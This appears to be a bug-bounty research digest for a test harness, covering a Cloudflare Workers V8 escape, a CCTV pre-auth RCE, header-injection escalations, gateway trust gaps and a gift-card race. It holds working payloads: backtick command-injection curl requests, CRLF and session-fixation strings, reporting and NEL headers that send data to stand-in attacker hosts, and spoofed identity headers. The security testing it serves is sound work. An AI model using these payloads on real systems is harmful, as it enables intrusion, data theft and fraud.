# 2026-12-18 — Cloudflare Workers V8 n-day + JSG confusion / embedded auth check that never exits / response header injection escalations / gateway↔backend trust gap / gift-card race

Harness-actionable extracts from the 2026-12-18 morning intel pass (X sweep since 2026-12-17T05:40:00Z). Full verbatim sources under `posts/` and `writeups/`.

## 1. Downstream JS-engine embedder: V8 n-day + host-wrapper confusion → cross-tenant memory read (Cloudflare Workers, Critical, $10k)

**Sources:** [S1r1u5_ thread](../../posts/S1r1u5_/2026-12-17-2133597817180656121.md) · https://x.com/S1r1u5_/status/2133597817180656121 · [Hacktron writeup](../../writeups/S1r1u5_/hacktron-breaking-cloudflare-workers-2026-12-17.md) · [PoC gist worker-target.js](../../writeups/S1r1u5_/hacktron-cloudflare-workers-poc-gist-worker-target.md) · [sol-ultra-chrome-exploit](../../writeups/S1r1u5_/hacktron-sol-ultra-chrome-exploit.md)

**Bug class:** tenant isolation break in a multi-tenant JS runtime. V8 `Array.prototype.sort()` type confusion CVE-2026-85046 (in-sandbox read/write; fixed upstream 7 Aug) was still live on Cloudflare Workers on 18 Aug — 11 days — despite a claimed <24h patch gap. Cloudflare also blocked runtime `WebAssembly.Module` compilation, so the Chrome Wasm heap-sandbox escape (CVE-2026-87491) was unusable. The escape came from a **workerd JSG wrapper-handle confusion**: the in-sandbox write swapped V8 handles between resource wrappers (`URLSearchParams` ↔ `ByteLengthQueuingStrategy` leaked a native pointer; then two Blob wrappers) without touching the shim that kept native objects alive → one native Blob freed by GC while a surviving wrapper still referenced it → arbitrary native read → other customers' Workers' memory (Stripe secrets, internal Cloudflare API tokens, deployment metadata). Native tcmalloc allocations may sit outside MPK protection (Check Point report cited; unconfirmed).

**How it was found:** LiveOverflow had an agent walk V8 commits for fixes not yet in Stable, then port the exploit Chrome macOS → d8 Linux → workerd; S1r1us supplied prior JSG research and a "CTF proxy" target.

**Checks to automate (any V8/JSCore/SpiderMonkey embedder: edge runtimes, Node-based SaaS sandboxes, desktop apps, DB extensions, game engines):**
- Version fingerprint: extract the V8/engine version (binary strings, `process.versions.v8`, `navigator.userAgent`, error-message strings) and diff against upstream fix commits, not just Chrome Stable releases. Flag embedders whose shipped engine predates an upstream security commit ("patch-gap n-day").
- Host-binding layer review: enumerate C++ objects exposed to JS (JSG wrappers, node bindings, N-API). For each wrapper, check that the JS-visible handle and the lifetime/GC root refer to the *same* native object, and that swapping handles between objects of different types is rejected. Test under an assumed in-sandbox read/write primitive (harness with a deliberately vulnerable engine build).
- Isolation invariant: two tenants in one process — write a canary secret in tenant B, attempt to read it from tenant A after triggering engine bugs; observe whether hardening (Wasm restrictions, MPK, heap sandbox) actually blocks the path.
- Cross-tenant leak evidence must include secrets belonging to another tenant (not just a pointer leak) — that is what made this Critical.

## 2. Embedded firmware: auth check that destroys the session but never exits + command injection + source disclosure (MacroView CCTV, pre-auth RCE)

**Sources:** [0xacb post](../../posts/0xacb/2026-12-17-2133575529492074959.md) · https://x.com/0xacb/status/2133575529492074959 · [SSD writeup](../../writeups/0xacb/ssd-macroview-pre-auth-rce-2026-12-17.md)

**Root causes:**
1. Auth guard `include "../login_timeout.php"` on protected pages calls `session_destroy()` and prints a `<script>top.location=index.html</script>` redirect **but never `exit`/`die`**, so the rest of the script runs. Browsers follow the redirect; curl/Burp do not.
2. `htdocs/dropbox/reg.php` (now reachable pre-auth): `system(sprintf("echo %s > /aux/access_token", $_POST["token"]))`; output echoed back via `printf('document.getElementById("token").value = "%s"', $token)` → visible command output.
3. Boa `ScriptAlias /cgi-bin/ <docroot>/cgi-bin/` + symlink `/work/cgi-bin/php -> docroot`: requesting the script **without** the `/cgi-bin/` prefix serves PHP source as a static file (Boa has no access control, follows symlinks).

**Exact requests shown:**
```
$ curl -vk 'http://target:port/cgi-bin/php/htdocs/dropbox/reg.php' -d 'token=`ls /`'      # output reflected in the JS assignment
$ curl -vk 'http://target:port/cgi-bin/php/htdocs/dropbox/reg.php' -d 'token=""'          # cleanup: overwrite /aux/access_token
$ curl -vk 'http://target:port/htdocs/dropbox/reg.php'                                    # source disclosure (no /cgi-bin/ prefix)
```

**Checks to automate (IoT / DVR / router / appliance web UIs, legacy PHP):**
- **Redirect-is-not-denial:** for every endpoint that answers with a 30x or a JS/meta redirect to login, compare the body length/content with an authenticated request using a non-browser client (curl with redirects *not* followed). If the protected content is present after the redirect marker, the guard failed open.
- Static pattern: auth include/guard (`session_*`, `login_timeout`, `check_auth`, `require_login`) that emits a redirect or `header("Location: ...")` without `exit`/`die`/`return` afterwards.
- Command injection: POST params into `system|exec|shell_exec|popen|passthru|sprintf` → shell; use backtick / `$( )` / `;` payloads and look for reflected output.
- Path-prefix execution bypass: request each script path with and without the CGI prefix (`/cgi-bin/`, `/cgi-bin/php/`) and via aliases; `<?php` / `<?` in a 200 response = source disclosure → feed discovered source back into the sink grep.
- Firmware RE: locate the web-server setup routine (here `sub_3A8F8` in stripped `h4`) to recover generated `boa.conf` aliases.

## 3. Response header injection: turn a "low" CRLF into XSS, session fixation, cache-stored XSS, and persistent exfil (PortSwigger, garethheyes)

**Sources:** [garethheyes thread](../../posts/garethheyes/2026-12-17-2133562065881337993.md) · https://x.com/garethheyes/status/2133562065881337993 · [writeup](../../writeups/garethheyes/portswigger-response-header-injection-2026-12-17.md)

**Detection signal:** any user input reflected into a response *header* (redirect `Location`, `Set-Cookie`, `Content-Disposition`, `Link`, custom headers). Probe with `%0d%0a`, **bare `%0a`**, `%0d`, and encoded variants; send over **HTTP/1.1** (HTTP/2 and HTTP/3 reject newlines in header values). Firefox splits header lines on a bare `\n` (`nsHttpTransaction.cpp`), so a CRLF-only filter is bypassed in Firefox.

**Payloads shown:**
- Firefox bare-LF split + body: `%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>`
- Firefox CSS via Link: `Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"`
- Safari session fixation: `/redirect?next=%0d%0aClear-Site-Data:%20%22cookies%22,%20%22storage%22%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax` (Safari needs HTTPS and quoted values; reliable variant = two responses, clear then set).
- Chrome cache-stored reflected XSS: inject `No-Vary-Search: params` + `Cache-Control: max-age=...` on a page with reflected XSS → same path with any query served from disk cache (survives restart). Only poisons later *cross-site top-level* navigations if planted via one.
- Reporting-based exfil: `Reporting-Endpoints: ep="https://attacker.example/collect"` plus
  - `Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep` (first 40 chars of inline scripts/handlers)
  - `Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; script-src 'report-sample' 'unsafe-inline'; report-to ep` (sink name + first 40 chars of every string passed to innerHTML/eval/setTimeout)
  - `Connection-Allowlist-Report-Only: ();report-to=ep` (full URL of every connection + document URL with query)
- Persistent NEL logger (~68 years): `Report-To: {"group":"collect","max_age":2147483647,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}` + `NEL: {"report_to":"collect","max_age":2147483647,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}` — reports full request URLs (reset tokens, access_token in query) for every later request to the origin.
- XSS past correct HTML escaping via compression: inject `Content-Encoding: br` (or gzip/deflate) and reflect a crafted compressed stream containing none of `< > " ' &`; Chrome decompresses before parsing and ignores trailing data. Example 43-byte brotli stream for `<script>alert(1)</script>` is in the writeup. Limits: stream must start the body; PHP ≥8.1 `htmlspecialchars` ENT_SUBSTITUTE turns bytes >0x7F into U+FFFD.

**Tools:** Frag (https://github.com/hackvertor/frag) — now has a CLI + agent skill, and Cloudflare Quick Tunnels for real sites without a domain ([post](../../posts/garethheyes/2026-12-17-2133590489299562888.md), [post](../../posts/garethheyes/2026-12-17-2133687876055712109.md)). DOM Invader HTML-attribute attack to enumerate CSP gadgets ([post](../../posts/garethheyes/2026-12-17-2133527670080045524.md)).

**Automation (check spec):**
```
for p in reflected_params_in_headers:
  for sep in ["%0d%0a", "%0a", "%0d", "%0a%20"]:   # bare LF matters for Firefox
    send over HTTP/1.1: inject sep + "X-Injected: 1"
    if raw response contains "\nX-Injected: 1" as its own header line: FLAG header-injection
  if flagged:
    test escalations: %0a%0a + body (Firefox), Link data:text/css (Firefox),
      Clear-Site-Data + Set-Cookie (Safari), No-Vary-Search: params + cacheable reflected XSS (Chrome),
      Reporting-Endpoints + report-only CSP/Trusted Types/Connection-Allowlist,
      NEL + Report-To (max_age 2147483647, success_fraction 1.0),
      Content-Encoding: br/gzip/deflate + encoded payload (XSS past escaping)
severity: never rate header injection Low until the escalation list is tested in each browser
```

## 4. Gateway ↔ backend trust gap (auth boundary between two components)

**Source:** [@mdp_sec](../../posts/mdp_sec/2026-12-17-2133457167004905740.md) · https://x.com/mdp_sec/status/2133457167004905740 — "the gateway assumes the backend checks the token. the backend trusts the header injected by the gateway." Reply: "teams slap an agent or mcp wrapper on the app and forget the auth boundary".

**Checks:**
- Find backends reachable directly (alternate hostnames, origin IPs behind CDN, internal ports leaked in JS/source maps, `/internal`, `/actuator`, gRPC-web). Call them **without** going through the gateway.
- Inject identity headers the gateway normally sets: `X-User-Id`, `X-User`, `X-Forwarded-User`, `X-Authenticated-User`, `X-Remote-User`, `X-Roles`, `X-Org-Id`, `X-Internal`, `X-Forwarded-For: 127.0.0.1`; also try header casing/underscore variants (`X_User_Id`) that proxies normalise differently.
- Strip the gateway's auth header/cookie and see whether the backend falls back to trusting a client-supplied identity.
- Newly added AI/agent/MCP wrappers: enumerate their routes and replay privileged tool calls without the app's session; check the wrapper forwards the caller's identity rather than a service identity.

## 5. Smaller items worth encoding

- **Chaining / reporting:** chain a medium info leak into full admin takeover and submit one report; triage may split the chain and pay the leak as Low — keep the end-to-end impact explicit in the report title and steps. Recon hygiene: paced requests through a mitmproxy layer, skip noisy brute-force recon. [@mdp_sec hidden tip #12](../../posts/mdp_sec/2026-12-17-2133532677324091436.md)
- **Gift-card purchase race:** "buy gift card race condition and u get 3-4x what u buy gift card for" — parallel purchase/redemption requests (single-packet attack) on gift-card buy/redeem/apply endpoints; check balance after the burst. [@mdp_sec](../../posts/mdp_sec/2026-12-18-2133715736132817083.md)
- **Patch bypass via config (IIS/.NET):** after a vendor patch, diff `web.config` switches that gate the new sanitization and test the legacy/alternate setting — NemesIIS follow-up reported High with preconditions ([irsdl](../../posts/irsdl/2026-12-17-2133613441910702147.md)).
- **Bounty evidence:** @naresh_1337 confirmed Immunefi critical in an audit competition, details undisclosed ([post](../../posts/naresh_1337/2026-12-17-2133679264860168557.md)).

---

## Telegram, HackerOne & CVE Additions (2026-12-18)

- **Smart-contract expired-deadline arithmetic (CosmicSignatureGameV3, 12.39 ETH — `defendor_eng/2474`):** `_extendMainPrizeTime()` adds `increment` to an already-expired `mainPrizeTime` without resetting to `block.timestamp`, allowing a post-expiry bidder to claim immediately. *Harness check:* flag any deadline extension `deadline += delta` lacking `max(deadline, block.timestamp)`.
- **SVG thumbnail proxy stored XSS (WordPress Openverse — `hackerone/reports/2026/4203838.md`):** unauthenticated stored XSS via SVG rendering on `api.openverse.org`. *Harness check:* probe image/thumbnail proxy endpoints with SVG MIME/content and check `Content-Type` / `Content-Disposition` / CSP.
- **S3 pre-signed URL Content-Type JS execution (`dailybountywriteup/15052`):** check pre-signed upload/download URLs for unsigned or attacker-overridable `Content-Type` / `response-content-type` parameters.
- **Proxy smuggling & ACL fail-open (Apache Traffic Server CVE-2026-150577 / CVE-2026-150536 / CVE-2026-150543) & PHP escaping bypasses (GHSA-2pc2-jj6q-5rph gb18030 SQLi, GHSA-8w5p-3fr7-83xp shell escape bypass):** prioritize reverse-proxy remap ACL boundary tests and multibyte/charset escaping checks on legacy PHP/MySQL targets.
